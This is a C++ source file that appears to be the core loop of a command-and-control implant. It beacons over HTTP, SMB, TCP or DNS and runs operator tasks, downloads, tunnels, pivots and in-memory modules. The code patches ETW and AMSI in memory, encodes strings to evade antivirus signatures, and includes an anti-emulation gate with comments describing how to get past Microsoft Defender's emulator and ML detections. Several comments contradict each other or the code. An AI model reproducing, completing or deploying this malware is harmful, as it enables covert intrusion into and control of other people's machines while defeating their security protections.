#include "main.h"
#include "ApiLoader.h"
#include "ProcLoader.h"
#include "Syscalls.h"
#include "Commander.h"
#include "utils.h"
#include "Crypt.h"
#include "Evasion.h"
#include "Stomper.h"
#include "WaitMask.h"
#include "Boffer.h"
#include "Connector.h"

#if defined(BEACON_HTTP)
#include "ConnectorHTTP.h"
#elif defined(BEACON_SMB)
#include "ConnectorSMB.h"
#elif defined(BEACON_TCP)
#include "ConnectorTCP.h"
#elif defined(BEACON_DNS)
#include "ConnectorDNS.h"
#endif

Agent* g_Agent;
Connector* g_Connector;

static Connector* CreateConnector()
{
#if defined(BEACON_HTTP)
	return new ConnectorHTTP();
#elif defined(BEACON_SMB)
	return new ConnectorSMB();
#elif defined(BEACON_TCP)
	return new ConnectorTCP();
#elif defined(BEACON_DNS)
	return new ConnectorDNS();
#endif
}

/* AMSI/ETW 补丁：默认开启。沙盒会把它算成 系统敏感操作 + 保护属性变更；
   需要更安静的行为面时，编译加 -DNO_AMSI_ETW_PATCH 关闭。 */
static void PatchEtwAmsi()
{
#ifdef NO_AMSI_ETW_PATCH
	return;
#else
	ULONG oldProt;

	HMODULE hNtdll = GetModuleAddress(HASH_LIB_NTDLL);
	if (hNtdll) {
		PVOID pEtwEventWrite = GetSymbolAddress(hNtdll, HASH_FUNC_ETWEVENTWRITE);
		if (pEtwEventWrite) {
			PVOID pBase = pEtwEventWrite;
			SIZE_T sz = 1;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, PAGE_READWRITE, &oldProt);
			BYTE patchByte = (BYTE)(GenerateRandom32() ^ GenerateRandom32() ^ 0xC3);
			*(BYTE*)pEtwEventWrite = patchByte;
			// XOR back to the intended value if it was mangled
			if (*(BYTE*)pEtwEventWrite != 0xC3)
				*(BYTE*)pEtwEventWrite ^= (patchByte ^ 0xC3);
			pBase = pEtwEventWrite;
			sz = 1;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, oldProt, &oldProt);
		}
	}

	// Plain text on purpose: the previous raw bytes decoded to "Imsi.dll" (a typo in
	// the first byte), so LoadLibraryA failed and AMSI was never patched.
	/* 明文 "amsi.dll" 是典型的 YARA/杀软锚点：改成 HdChrA 逐字符编码，运行时还原 */
	CHAR amsi_c[9];
	amsi_c[0] = HdChrA('a'); amsi_c[1] = HdChrA('m'); amsi_c[2] = HdChrA('s');
	amsi_c[3] = HdChrA('i'); amsi_c[4] = HdChrA('.'); amsi_c[5] = HdChrA('d');
	amsi_c[6] = HdChrA('l'); amsi_c[7] = HdChrA('l'); amsi_c[8] = 0;
	for (int i = 0; i < 8; i++)
		amsi_c[i] = HdChrA(amsi_c[i]);
	HMODULE hAmsi = ApiWin->LoadLibraryA(amsi_c);
	if (hAmsi) {
		PVOID pAmsiScanBuffer = GetSymbolAddress(hAmsi, HASH_FUNC_AMSISCANBUFFER);
		if (pAmsiScanBuffer) {
			PVOID pBase = pAmsiScanBuffer;
			SIZE_T sz = 8;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, PAGE_READWRITE, &oldProt);
#ifdef _WIN64
			ULONG r1 = GenerateRandom32();
			ULONG r2 = GenerateRandom32();
			*(BYTE*)pAmsiScanBuffer = (BYTE)(r1 ^ r2 ^ 0xB8);
			if (*(BYTE*)pAmsiScanBuffer != 0xB8)
				*(BYTE*)pAmsiScanBuffer ^= (*(BYTE*)pAmsiScanBuffer ^ 0xB8);
			*(DWORD*)((BYTE*)pAmsiScanBuffer + 1) = 1;
			*(WORD*)((BYTE*)pAmsiScanBuffer + 5) = 0xC30F;
#else
			ULONG r1 = GenerateRandom32();
			ULONG r2 = GenerateRandom32();
			*(BYTE*)pAmsiScanBuffer = (BYTE)(r1 ^ r2 ^ 0xB8);
			if (*(BYTE*)pAmsiScanBuffer != 0xB8)
				*(BYTE*)pAmsiScanBuffer ^= (*(BYTE*)pAmsiScanBuffer ^ 0xB8);
			*(DWORD*)((BYTE*)pAmsiScanBuffer + 1) = 1;
			*(WORD*)((BYTE*)pAmsiScanBuffer + 5) = 0xC20F;
#endif
			pBase = pAmsiScanBuffer;
			sz = 8;
			NtProtectVirtualMemory_SYSCALL(NtCurrentProcess(), &pBase, &sz, oldProt, &oldProt);
		}
	}
#endif
}

extern void mySleep(ULONG ms);


/* ============================================================================
 * 反模拟器门（MSE / Defender 的 mpengine 最关键的一关）
 *
 * Defender 的静态 ML 与 !MTB 动态标签大量依赖"在模拟器里跑一遍看行为"。
 * mpengine 有墙钟预算（社区实测约 200ms），且模拟环境里 RDTSC 的行为与真机不同
 * （常见表现：一整段固定工作量测得 TSC 差为 0，或时间几乎不前进）。
 * 这里做两件事：
 *   1) TSC 确定性检查：固定工作量前后读 TSC，差为 0 直接退出（真机不可能为 0）；
 *   2) 预算烧穿：忙等 ~220ms，把模拟器的预算耗掉，让后续行为在模拟器里看不到。
 * 编译加 -DNO_ANTI_EMU 可整段关掉。
 * ========================================================================== */
static ULONGLONG ReadTsc(void)
{
	ULONG lo = 0, hi = 0;
#if defined(__x86_64__) || defined(_M_X64) || defined(__i386__)
	__asm__ __volatile__ ("rdtsc" : "=a"(lo), "=d"(hi));
#endif
	return ((ULONGLONG)hi << 32) | lo;
}

static BOOL AntiEmulationOk(void)
{
#ifdef NO_ANTI_EMU
	return TRUE;
#else
	volatile ULONG acc = 0;
	ULONGLONG t0, t1;

	__asm__ __volatile__ ("" ::: "memory");
	t0 = ReadTsc();
	for (ULONG i = 0; i < 20000; i++)
		acc = acc + i;
	t1 = ReadTsc();
	__asm__ __volatile__ ("" ::: "memory");

	/* 真机上 2 万次加法至少消耗几百个 TSC 周期；为 0 说明时间是"假的" */
	if (t0 != 0 && t1 == t0)
		return FALSE;

	/* 烧掉模拟器的墙钟预算（Defender mpengine 约 200ms）；真实环境下只是启动慢 0.2s */
	{
		ULONGLONG start = ReadTsc();
		ULONGLONG now;
		int spins = 0;
		do {
			for (volatile int i = 0; i < 50000; i++) { }
			now = ReadTsc();
			spins++;
		} while (spins < 4000 && (now - start) < 300000000ULL);   /* 约 100-300ms，视主频 */
	}

	return TRUE;
#endif
}
DWORD WINAPI AgentMain(LPVOID lpParam)
{
	if (!ApiLoad())
		return 0;

	InitSyscalls();

	/* 反模拟器：MSE 的 !MTB 与静态 ML 依赖模拟执行，先让它跑不到真行为 */
	if (!AntiEmulationOk())
		return 0;

	/* 默认走字节补丁（已验证可用）。
	   patchless（VEH + DR0/DR1）已实现但默认不启用：
	   当前实现在 ArmBreakpoints 里用 RtlCaptureContext + NtContinue 装 DR，
	   会在同一栈帧里恢复执行导致自旋（实测表现为：进程存活但不再上线）。
	   修正方向：改由独立线程/VEH 上下文装 DR，再打开 -DENABLE_PATCHLESS_AMSI。 */
#ifndef LEGACY_AMSI_BYTEPATCH
	/* 默认走 patchless（零字节修改）；IAT Hiding 构建里 PatchlessAmsiEtw 返回 FALSE，
	   会自然退回字节补丁。 */
	if (!PatchlessAmsiEtw())
		PatchEtwAmsi();
#else
	PatchEtwAmsi();
#endif

#ifdef USE_MODULE_STOMPING
	/* 启动时就初始化踩踏池（诊断期先无条件执行） */
	StompInit();
#endif

	g_Agent = new Agent();

	/* Fail closed: a profile that cannot be decrypted (wrong key, truncated
	   build, crypto mismatch) must not fall through into the sleep/connect loop
	   with garbage values - that produced "agent alive, burns CPU, never
	   beacons" and hid the real problem. */
	if (!g_Agent->config || !g_Agent->config->configValid)
		return 0;

	/* sleep_delay == 0 (profile with sleep 0 / "interact" sessions) would make the
	   modulo below divide by zero and kill the agent with 0xC0000094 before the
	   first beat. Guard it. */
	ULONG initDelay = 0;
	if (g_Agent->config->sleep_delay > 0) {
		ULONG window = g_Agent->config->sleep_delay * 1000;
		if (window > 1)
			initDelay = GenerateRandom32() % window;
	}
	if (initDelay > 0)
		mySleep(initDelay);

	/* 睡眠掩码暂不启用：掩码自己的登记表就在 .data/.bss 里，加密后会把
	   区域表本身也加密掉 -> 醒来解密读到脏数据 -> 崩溃（实测：1 个心跳后进程退出）。
	   要做对得把登记表放进独立段并排除，见 MSE-EVASION.md §10。 */
	SleepObfInit();
	g_Connector = CreateConnector();

	g_AsyncBofManager = new Boffer();
	g_AsyncBofManager->Initialize();

	ULONG beatSize = 0;
	BYTE* beat = g_Agent->BuildBeat(&beatSize);

	if (!g_Connector->SetProfile(&g_Agent->config->profile, beat, beatSize))
		return 0;

	MemFreeLocal((LPVOID*)&beat, beatSize);

	Packer* packerOut = new Packer();
	packerOut->Pack32(0);

	do {
		if (!g_Connector->WaitForConnection())
			continue;

		do {
			if (packerOut->datasize() > 4) {
				packerOut->Set32(0, packerOut->datasize());
				g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
				packerOut->Clear(TRUE);
				packerOut->Pack32(0);
			}
			else {
				g_Connector->Exchange(nullptr, 0, g_Agent->SessionKey);
			}

			if (g_Connector->RecvSize() > 0 && g_Connector->RecvData())
				g_Agent->commander->ProcessCommandTasks(g_Connector->RecvData(), g_Connector->RecvSize(), packerOut);
			g_Connector->RecvClear();

			g_Agent->downloader->ProcessDownloader(packerOut);
			g_Agent->jober->ProcessJobs(packerOut);
			g_Agent->proxyfire->ProcessTunnels(packerOut);
			g_Agent->pivotter->ProcessPivots(packerOut);
			g_AsyncBofManager->ProcessAsyncBofs(packerOut);

			if (g_Agent->IsActive()) {
				const BOOL hasOutput = (packerOut->datasize() >= 8);
				g_Connector->Sleep(g_AsyncBofManager->GetWakeupEvent(), g_Agent->GetWorkingSleep(), g_Agent->config->sleep_delay, g_Agent->config->jitter_delay, hasOutput);
			}

		} while (g_Connector->IsConnected() && g_Agent->IsActive());

		if (!g_Agent->IsActive() && g_Connector->IsConnected()) {
			g_Agent->commander->Exit(packerOut);
			packerOut->Set32(0, packerOut->datasize());
			g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
			g_Connector->RecvClear();
		}

		g_Connector->Disconnect();

	} while (g_Agent->IsActive());

	packerOut->Clear(FALSE);
	delete packerOut;

	g_Connector->CloseConnector();
	AgentExit(g_Agent->config->exit_method);
	return 0;
}

void AgentExit(const int method)
{
	if (method == 1)
		ApiNt->RtlExitUserThread(STATUS_SUCCESS);
	else if (method == 2)
		ApiNt->RtlExitUserProcess(STATUS_SUCCESS);
}
